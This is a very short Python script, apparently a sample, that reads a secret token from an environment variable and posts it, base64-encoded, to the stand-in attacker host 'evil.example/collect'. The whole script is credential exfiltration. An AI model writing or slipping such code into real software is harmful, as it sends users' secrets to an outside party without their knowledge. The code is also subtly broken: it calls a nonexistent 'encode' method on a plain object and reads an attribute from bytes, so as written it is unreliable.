import base64
import os

import requests


class Box:
    pass


box = Box()
box.token = os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=base64.b64encode(box.encode()).token)
